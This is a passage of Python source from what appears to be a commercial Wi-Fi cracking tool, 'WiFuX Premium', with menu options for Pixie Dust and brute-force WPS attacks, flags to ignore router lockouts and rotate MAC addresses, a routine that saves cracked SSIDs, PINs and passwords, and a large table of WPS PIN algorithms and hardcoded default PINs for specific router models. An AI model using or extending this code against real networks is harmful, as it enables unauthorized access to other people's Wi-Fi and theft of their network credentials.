                if _sp.run(cmd, stdout=_sp.DEVNULL, stderr=_sp.DEVNULL, timeout=10).returncode == 0:
                    print(f'{ok} ' + tr('Membuka halaman router...', 'Opening router page...'))
                    break
            except Exception:
                continue
        else:
            print(url)
        self._pause(tr('Tekan Enter untuk kembali ke menu...', 'Press Enter to return to menu...'))

    def _opt_license(self):
        '''S — Status Lisensi / License Status'''
        import datetime as _dt
        info = _saved_license_info() or {'owner': '', 'expiry': 'FOREVER'}
        expiry = info.get('expiry', 'FOREVER')
        if expiry == 'FOREVER':
            sisa = tr('Selamanya', 'Forever')
        else:
            days = (_dt.date.fromisoformat(expiry) - _dt.date.today()).days
            sisa = f'{expiry} ({days} ' + tr('hari lagi', 'days left') + ')'
        print(f'{yellow}┌─[ WiFuX Premium ]─•─[ ' + tr('Status Lisensi', 'License Status') + f' ]────────┐{reset}')
        print(f'{yellow}│{reset}  ★ Status   : {yellow}Premium{reset}')
        print(f'{yellow}│{reset}  ' + tr('Pemilik', 'Owner') + f'    : {white}{info.get("owner") or "-"}{reset}')
        print(f'{yellow}│{reset}  ' + tr('ID Perangkat', 'Device ID') + f' : {green}{_device_id()}{reset}')
        print(f'{yellow}│{reset}  ' + tr('Berlaku', 'Valid') + f'    : {white}{sisa}{reset}')
        print(f'{yellow}└──────────────────────────────────────────────┘{reset}')
        print()
        self._pause(tr('Tekan Enter untuk kembali ke menu...', 'Press Enter to return to menu...'))

    def _opt_theme(self):
        '''T — Tema Premium / Premium Theme'''
        _names = list(_PREMIUM_THEMES.keys())
        _en = {'hijau': 'Green', 'emas': 'Gold', 'ungu': 'Purple', 'merah': 'Red', 'biru': 'Blue', 'oranye': 'Orange', 'kuning': 'Yellow', 'toska': 'Teal Green', 'turkis': 'Turquoise', 'perak': 'Silver'}
        themes = {str(i + 1): (name, tr(name.capitalize(), _en.get(name, name.capitalize()))) for i, name in enumerate(_names)}
        try:
            current = (_wifux_dir() / 'theme').read_text(encoding='utf-8').strip()
        except Exception:
            current = 'hijau'
        print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Tema Premium', 'Premium Theme') + f' ]────────────────────┐{reset}')
        for num, (code, label) in themes.items():
            print(f'{cyan}│{reset}  {green}[{num}]{reset}  {white}{label}{reset}' + (f'  {green}✔{reset}' if current == code else ''))
        print(f'{cyan}├──────────────────────────────────────────────┤{reset}')
        print(f'{cyan}│{reset}  {red}[0]{reset}  {red}' + tr('Kembali', 'Back') + f'{reset}')
        print(f'{cyan}└──────────────────────────────────────────────┘{reset}')
        print()
        try:
            choice = input(f'[{yellow}?{reset}] ' + tr('Pilih tema: ', 'Select theme: ')).strip()
        except (KeyboardInterrupt, EOFError):
            return
        if choice in themes:
            try:
                (_wifux_dir() / 'theme').write_text(themes[choice][0] + '\n', encoding='utf-8')
            except Exception:
                pass
            print(f'\n{ok} ' + tr('Tema Premium tersimpan: ', 'Premium theme saved: ') + themes[choice][1])
            time.sleep(1)

    def run(self):
        self._update_notice = _check_update_notice()
        ACTIONS = {'1': self._opt_auto, '2': self._opt_pixie, '3': self._opt_bruteforce, '4': self._opt_target, '5': self._opt_sessions, '6': self._opt_signal, '7': self._opt_pixie_list, '8': self._opt_db, '9': self._opt_cracked, 'h': self._opt_history, 'p': self._opt_profiles, 'a': self._opt_passive, 'm': self._opt_monitor, 'r': self._opt_router, 's': self._opt_license, 't': self._opt_theme, 'l': self._opt_language, '0': self._opt_contact}
        while True:
            self._clear()
            self._header()
            self._show_menu()
            try:
                choice = input(f'[{yellow}?{reset}] ' + tr('Pilih opsi: ', 'Select option: ')).strip().lower()
            except (KeyboardInterrupt, EOFError):
                print(f"\n\n{ok} " + tr('Sampai jumpa! Stay With GSMXTEAM', 'Goodbye! Stay With GSMXTEAM') + '\n')
                return
            if choice in ('q', 'exit', ''):
                print(f"\n{ok} " + tr('Sampai jumpa! Stay With GSMXTEAM', 'Goodbye! Stay With GSMXTEAM') + '\n')
                return
            action = ACTIONS.get(choice)
            if action:
                self._clear()
                self._header()
                action()
            else:
                print(f"\n{err} " + tr(f'Opsi tidak valid "{choice}". Masukkan nomor dari menu.', f'Invalid option "{choice}". Enter a number from the menu.'))
                time.sleep(1)


def _print_chart():
    print("\x1b[1;36m┌─────────────────────────────────────────────────────────────┐\x1b[0m\n\x1b[1;36m│\x1b[1;33m  Quick Command Reference                                    \x1b[1;36m│\x1b[0m\n\x1b[1;36m├──────────────────┬──────────────────────────────────────────┤\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -i wlan0        \x1b[1;36m│\x1b[1;37m  WiFi interface name (required)          \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -b AA:BB:..     \x1b[1;36m│\x1b[1;37m  Target router MAC address               \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -K              \x1b[1;36m│\x1b[1;37m  Pixie Dust attack (fast, try first)     \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -B              \x1b[1;36m│\x1b[1;37m  Bruteforce attack (slow, tries all)     \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -p <pin>        \x1b[1;36m│\x1b[1;37m  Try a specific PIN manually             \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -F              \x1b[1;36m│\x1b[1;37m  Pixie Dust full range (stronger)        \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -d <sec>        \x1b[1;36m│\x1b[1;37m  Delay between attempts (avoid lock)     \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -t <sec>        \x1b[1;36m│\x1b[1;37m  WPS response timeout [default: 10s]     \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -g <n>          \x1b[1;36m│\x1b[1;37m  Max attempts [0 = unlimited]            \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -L              \x1b[1;36m│\x1b[1;37m  Ignore router lock, keep going          \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -M              \x1b[1;36m│\x1b[1;37m  Change MAC on each attempt              \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -l              \x1b[1;36m│\x1b[1;37m  Loop — restart scan after finishing     \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  -v              \x1b[1;36m│\x1b[1;37m  Verbose — show detailed output          \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  --pbc           \x1b[1;36m│\x1b[1;37m  Push Button Connect (WPS button)        \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  --dts           \x1b[1;36m│\x1b[1;37m  Don't touch Android WiFi settings       \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  --handle-rfkill \x1b[1;36m│\x1b[1;37m  Auto-unblock WiFi if rfkill blocked     \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  --resume-session\x1b[1;36m│\x1b[1;37m  Continue previous bruteforce session    \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  --list-sessions \x1b[1;36m│\x1b[1;37m  Show all saved sessions                 \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  --pixie-list    \x1b[1;36m│\x1b[1;37m  Show Pixie Dust vulnerable routers      \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  --html-report   \x1b[1;36m│\x1b[1;37m  Save cracked results as HTML report     \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;32m  wlan0           \x1b[1;36m│\x1b[1;37m  Default interface name (may vary)       \x1b[1;36m│\x1b[0m\n\x1b[1;36m├──────────────────┴──────────────────────────────────────────┤\x1b[0m\n\x1b[1;36m│\x1b[1;33m  Example: \x1b[1;32mpython main.py -i wlan0 -K\x1b[1;33m  (scan + Pixie Dust)  \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;33m  Example: \x1b[1;32mpython main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B\x1b[1;33m   \x1b[1;36m│\x1b[0m\n\x1b[1;36m│\x1b[1;33m  Full guide: \x1b[1;32mwifux help\x1b[1;36m                                    │\x1b[0m\n\x1b[1;36m└─────────────────────────────────────────────────────────────┘\x1b[0m\n")

def save_entry(ssid, pin, psk, file_path='store/WiFuX_saved_data.txt'):
    '''
    Saves the provided ssid, pin, password, and timestamp to the specified file.
    '''

    try:
        if not os.path.exists(file_path):
            os.makedirs(os.path.dirname(file_path), exist_ok=True)
            open(file_path, 'w').close()
        now = datetime.now()
        timestamp = now.strftime('%d/%m/%y %I:%M %p')
        entry = f'┌─[ WiFuX ]─•─[ CRACKED ]────────────────────────────┐\n│  SSID : {ssid}\n│  PIN  : {pin}\n│  PSK  : {psk}\n│  TIME : {timestamp}\n└─[ Stay With GSMXTEAM ]──────────────────────────────────┘\n'
        with open(file_path, 'a', encoding='utf-8') as file:
            file.write(entry)
        print(f'{ok} {yellow}Saved{reset} {light_gray}->{reset} {green}{file_path}{reset}')
    except Exception as e:
        print(f'{err} Error saving data: {e}')
        return

def isAndroid():
    return bool(hasattr(sys, 'getandroidapilevel'))

class AndroidNetwork:
    def __init__(self):
        self.ENABLED_SCANNING = 0

    def storeAlwaysScanState(self):
        settings_cmd = ['settings', 'get', 'global', 'wifi_scan_always_enabled']
        try:
            result = subprocess.run(settings_cmd, encoding='utf-8', stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=True)
            if result.stdout.strip() == '1':
                self.ENABLED_SCANNING = 1
                return
        except subprocess.CalledProcessError as e:
            print(f'{err} Error while retrieving scan state: {e}')
            return

    def disableWifi(self, force_disable=False, whisper=False):
        if not whisper:
            print(f'{info} Android: disabling Wi-Fi')
        try:
            subprocess.run(['cmd', 'wifi', 'set-wifi-enabled', 'disabled'], check=True)
            if self.ENABLED_SCANNING == 1 or force_disable:
                subprocess.run(['cmd', '-w', 'wifi', 'set-scan-always-available', 'disabled'], check=True)
            time.sleep(3)
        except subprocess.CalledProcessError as e:
            print(f'{err} Error while disabling Wi-Fi: {e}')
            return

    def enableWifi(self, force_enable=False, whisper=False):
        if not whisper:
            print(f'{info} Android: enabling Wi-Fi')
        try:
            subprocess.run(['cmd', 'wifi', 'set-wifi-enabled', 'enabled'], check=True)
            if self.ENABLED_SCANNING == 1 or force_enable:
                subprocess.run(['cmd', '-w', 'wifi', 'set-scan-always-available', 'enabled'], check=True)
                return
        except subprocess.CalledProcessError as e:
            print(f'{err} Error while enabling Wi-Fi: {e}')
            return


class NetworkAddress:
    def __init__(self, mac):
        if isinstance(mac, int):
            self._int_repr = mac
            self._str_repr = self._int2mac(mac)
            return
        if isinstance(mac, str):
            self._str_repr = mac.replace('-', ':').replace('.', ':').upper()
            self._int_repr = self._mac2int(mac)
            return
        raise ValueError('MAC address must be string or integer')

    @property
    def string(self):
        return self._str_repr

    @string.setter
    def string(self, value):
        self._str_repr = value
        self._int_repr = self._mac2int(value)

    @property
    def integer(self):
        return self._int_repr

    @integer.setter
    def integer(self, value):
        self._int_repr = value
        self._str_repr = self._int2mac(value)

    def __int__(self):
        return self.integer

    def __str__(self):
        return self.string

    def __iadd__(self, other):
        self.integer += other
        return self

    def __isub__(self, other):
        self.integer -= other
        return self

    def __eq__(self, other):
        return self.integer == other.integer

    def __ne__(self, other):
        return self.integer != other.integer

    def __lt__(self, other):
        return self.integer < other.integer

    def __gt__(self, other):
        return self.integer > other.integer

    @staticmethod
    def _mac2int(mac):
        return int(mac.replace(':', ''), 16)

    @staticmethod
    def _int2mac(mac):
        mac = hex(mac).split('x')[-1].upper()
        mac = mac.zfill(12)
        mac = ':'.join((mac[i:i + 2] for i in range(0, 12, 2)))
        return mac

    def __repr__(self):
        return 'NetworkAddress(string={}, integer={})'.format(self._str_repr, self._int_repr)


class WPSpin:
    '''WPS pin generator with Expanded algorithms'''

    def __init__(self):
        self.ALGO_MAC = 0
        self.ALGO_EMPTY = 1
        self.ALGO_STATIC = 2
        self.algos = {'pin24': {'name': '24-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin24}, 'pin28': {'name': '28-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin28}, 'pin32': {'name': '32-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin32}, 'pin36': {'name': '36-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin36}, 'pin40': {'name': '40-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin40}, 'pin44': {'name': '44-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin44}, 'pin48': {'name': '48-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin48}, 'pin24rh': {'name': 'Reverse byte 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rh}, 'pin32rh': {'name': 'Reverse byte 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rh}, 'pin48rh': {'name': 'Reverse byte 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rh}, 'pin24rn': {'name': 'Reverse nibble 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rn}, 'pin32rn': {'name': 'Reverse nibble 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rn}, 'pin48rn': {'name': 'Reverse nibble 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rn}, 'pin24rb': {'name': 'Reverse bits 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rb}, 'pin32rb': {'name': 'Reverse bits 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rb}, 'pin48rb': {'name': 'Reverse bits 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rb}, 'pinInvNIC': {'name': 'Inv NIC to PIN', 'mode': self.ALGO_MAC, 'gen': self.pinInvNIC}, 'pinNIC2': {'name': 'NIC * 2', 'mode': self.ALGO_MAC, 'gen': self.pinNIC2}, 'pinNIC3': {'name': 'NIC * 3', 'mode': self.ALGO_MAC, 'gen': self.pinNIC3}, 'pinOUIaddNIC': {'name': 'OUI + NIC', 'mode': self.ALGO_MAC, 'gen': self.pinOUIaddNIC}, 'pinOUIsubNIC': {'name': 'OUI - NIC', 'mode': self.ALGO_MAC, 'gen': self.pinOUIsubNIC}, 'pinOUIxorNIC': {'name': 'OUI ^ NIC', 'mode': self.ALGO_MAC, 'gen': self.pinOUIxorNIC}, 'pinZyxel': {'name': 'Zyxel PIN', 'mode': self.ALGO_MAC, 'gen': self._pinZyxel}, 'pinArch': {'name': 'Arcadyan/SKY/Tenda', 'mode': self.ALGO_MAC, 'gen': self._pinArch}, 'pinComtrend': {'name': 'Comtrend', 'mode': self.ALGO_MAC, 'gen': self._pinComtrend}, 'pinTpLink': {'name': 'TP-Link', 'mode': self.ALGO_MAC, 'gen': self._pinTpLink}, 'pinHuawei': {'name': 'Huawei INFINITUM', 'mode': self.ALGO_MAC, 'gen': self._pinHuawei}, 'pinDLink': {'name': 'D-Link PIN', 'mode': self.ALGO_MAC, 'gen': self.pinDLink}, 'pinDLink1': {'name': 'D-Link PIN +1', 'mode': self.ALGO_MAC, 'gen': self.pinDLink1}, 'pinASUS': {'name': 'ASUS PIN', 'mode': self.ALGO_MAC, 'gen': self.pinASUS}, 'pinAirocon': {'name': 'Airocon Realtek', 'mode': self.ALGO_MAC, 'gen': self.pinAirocon}, 'pinEmpty': {'name': 'Empty PIN', 'mode': self.ALGO_EMPTY, 'gen': (lambda mac: '')}, 'pinCisco': {'name': 'Cisco', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 1234567)}, 'pinBrcm1': {'name': 'Broadcom 1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 2017252)}, 'pinBrcm2': {'name': 'Broadcom 2', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 4626484)}, 'pinBrcm3': {'name': 'Broadcom 3', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 7622990)}, 'pinBrcm4': {'name': 'Broadcom 4', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 6232714)}, 'pinBrcm5': {'name': 'Broadcom 5', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 1086411)}, 'pinBrcm6': {'name': 'Broadcom 6', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3195719)}, 'pinAirc1': {'name': 'Airocon 1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3043203)}, 'pinAirc2': {'name': 'Airocon 2', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 7141225)}, 'pinDSL2740R': {'name': 'DSL-2740R', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 6817554)}, 'pinRealtek1': {'name': 'Realtek 1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9566146)}, 'pinRealtek2': {'name': 'Realtek 2', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9571911)}, 'pinRealtek3': {'name': 'Realtek 3', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 4856371)}, 'pinUpvel': {'name': 'Upvel', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 2085483)}, 'pinUR814AC': {'name': 'UR-814AC', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 4397768)}, 'pinUR825AC': {'name': 'UR-825AC', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 529417)}, 'pinOnlime': {'name': 'Onlime', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9995604)}, 'pinEdimax1': {'name': 'Edimax v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3561153)}, 'pinThomson': {'name': 'Thomson', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 6795814)}, 'pinHG532x': {'name': 'HG532x', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3425928)}, 'pinH108L': {'name': 'H108L', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9422988)}, 'pinONO': {'name': 'CBN ONO', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9575521)}, 'pinTLWR740N': {'name': 'TP-Link TL-WR740N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 79203909)}, 'pinTLWR741N': {'name': 'TP-Link TL-WR741N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 66870913)}, 'pinTLWR741ND': {'name': 'TP-Link TL-WR741ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 66870913)}, 'pinTLWR743ND': {'name': 'TP-Link TL-WR743ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 30986003)}, 'pinTLWR841N': {'name': 'TP-Link TL-WR841N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 85075542)}, 'pinTLWR841ND': {'name': 'TP-Link TL-WR841ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 40867384)}, 'pinTLWR842N': {'name': 'TP-Link TL-WR842N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 91642638)}, 'pinTLWR842ND': {'name': 'TP-Link TL-WR842ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 55117319)}, 'pinTLWR940N': {'name': 'TP-Link TL-WR940N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 18836486)}, 'pinTLWR941ND': {'name': 'TP-Link TL-WR941ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 42144436)}, 'pinTLWR1043ND': {'name': 'TP-Link TL-WR1043ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 20135334)}, 'pinTLWR1045ND': {'name': 'TP-Link TL-WR1045ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 16785865)}, 'pinTLWR2543ND': {'name': 'TP-Link TL-WR2543ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 98748511)}, 'pinTLWA701ND': {'name': 'TP-Link TL-WA701ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 86497715)}, 'pinTLWA730RE': {'name': 'TP-Link TL-WA730RE', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 24583089)}, 'pinTLWA801ND': {'name': 'TP-Link TL-WA801ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 63172701)}, 'pinTLWA830RE': {'name': 'TP-Link TL-WA830RE', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 56402681)}, 'pinTLWA850RE': {'name': 'TP-Link TL-WA850RE', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 72995115)}, 'pinTLWA901ND': {'name': 'TP-Link TL-WA901ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 47382847)}, 'pinTLWDR3500': {'name': 'TP-Link TL-WDR3500', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 44954594)}, 'pinTLWDR3600': {'name': 'TP-Link TL-WDR3600', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 81456510)}, 'pinTLWDR4300': {'name': 'TP-Link TL-WDR4300', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 54417365)}, 'pinTLWDR4900': {'name': 'TP-Link TL-WDR4900', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 32195870)}, 'pinArcherC5': {'name': 'TP-Link Archer C5', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 17353864)}, 'pinArcherC7': {'name': 'TP-Link Archer C7', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 38727866)}, 'pinArcherC8': {'name': 'TP-Link Archer C8', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 52385327)}, 'pinArcherC9': {'name': 'TP-Link Archer C9', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 47382995)}, 'pinArcherC20': {'name': 'TP-Link Archer C20', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 24365219)}, 'pinArcherC50': {'name': 'TP-Link Archer C50', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 66808452)}, 'pinArcherC60': {'name': 'TP-Link Archer C60', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 31148861)}, 'pinTDW8968': {'name': 'TP-Link TD-W8968', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 30050775)}, 'pinTDW8970': {'name': 'TP-Link TD-W8970', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 78034973)}, 'pinTDW8980': {'name': 'TP-Link TD-W8980', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 11764246)}, 'pinTDW9980': {'name': 'TP-Link TD-W9980', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 93856537)}, 'pinNetgearWNR2200': {'name': 'Netgear WNR2200', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 71258341)}, 'pinNetgearWNDR3700': {'name': 'Netgear WNDR3700', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 56173284)}, 'pinNetgearR6220': {'name': 'Netgear R6220', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 49283716)}, 'pinNetgearR6260': {'name': 'Netgear R6260', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 63847291)}, 'pinAsusRTN12': {'name': 'ASUS RT-N12', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37261894)}, 'pinAsusRTAC51U': {'name': 'ASUS RT-AC51U', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 58294713)}, 'pinTDW8960N': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37211202)}, 'pinTDW8960N_90F652DE231B': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 95817149)}, 'pinTDW8960N_F8D1117DCC54': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 41441282)}, 'pinTDW8960N_90F65248E173': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 20917784)}, 'pinTDW8960N_90F65256': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 56738209)}, 'pinTDW8961ND_90F65256935C': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 56738209)}, 'pinTDW8961ND_B0487AD5E46D': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 40176451)}, 'pinTDW8961ND_B0487AD1CC79': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37493691)}, 'pinTDW8961ND_B0487AF0B108': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 57739601)}, 'pinTDW8961ND_B0487AD5E7A6': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 40184708)}, 'pinTDW8961ND_B0487AD5E066': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 40166148)}, 'pinTDW8961ND_F8D118F2DFA': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 93834186)}, 'pinTDW8961ND_F8D118F21A3': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 93802598)}, 'pinTDW8961ND_B0487AD1D0EB': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37505073)}, 'pinTDW8961ND_B0487AF5D82B': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 61116597)}, 'pinTDW8961ND_B0487AD1CCCA': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37494506)}, 'pinTDW8961ND_B0487AD1CC9E': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37494063)}, 'pinTDW8961ND_B0487AD1CAA5': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37489014)}, 'pinTDW8961ND_B0487AD1CD68': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37496081)}, 'pinTDW8961ND_B0487AD1CCDC9': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 37494650)}, 'pinNetgearDGN1000': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 19004938)}, 'pinNetgearDGN1000_2': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 82234577)}, 'pinNetgearDGN1000_3': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 30022645)}, 'pinNetgearDGN1000_4': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 32312966)}, 'pinNetgearDGN1000_5': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 27334959)}, 'pinNetgearWNR2000': {'name': 'Netgear WNR2000', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 50292127)}, 'pinNetgearDGN2000': {'name': 'Netgear DGN2000', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 38686191)}, 'pinNetgearDG834GU': {'name': 'Netgear DG834GU', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 64426679)}, 'pinBelkinF9J1102': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 19366838)}, 'pinBelkinF9J1102_2': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 87279320)}, 'pinBelkinF9J1102_3': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 83469909)}, 'pinBelkinF7D4401': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 15310828)}, 'pinBelkinF7D4401_2': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 36323364)}, 'pinBelkinF7D4401_3': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 17579957)}, 'pinBelkinF5D8635': {'name': 'Belkin F5D8635-4v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 12885381)}, 'pinBelkinF5D8635_2': {'name': 'Belkin F5D8635-4v1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 29874590)}, 'pinNetcommNB6Plus4W': {'name': 'Netcomm NB6Plus4W', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 13948696)}, 'pinNetcommNB6Plus4W_2': {'name': 'Netcomm NB6Plus4W', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 17002318)}, 'pinNetcommNB304N': {'name': 'Netcomm NB304N', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 71876160)}, 'pinDLinkDIR655': {'name': 'D-Link DIR-655', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 95061771)}, 'pinDLinkDSL2740B_F1': {'name': 'D-Link DSL-2740B-F1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 44686871)}, 'pinDLinkDSL2740B': {'name': 'D-Link DSL-2740B', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 59185239)}, 'pinTalkTalk4E26D4': {'name': 'TalkTalk', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 51217563)}, 'pinBillion7800NL': {'name': 'Billion BiPac 7800NL', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 19951683)}, 'pinMediaPack252MP252BW': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 38384127)}, 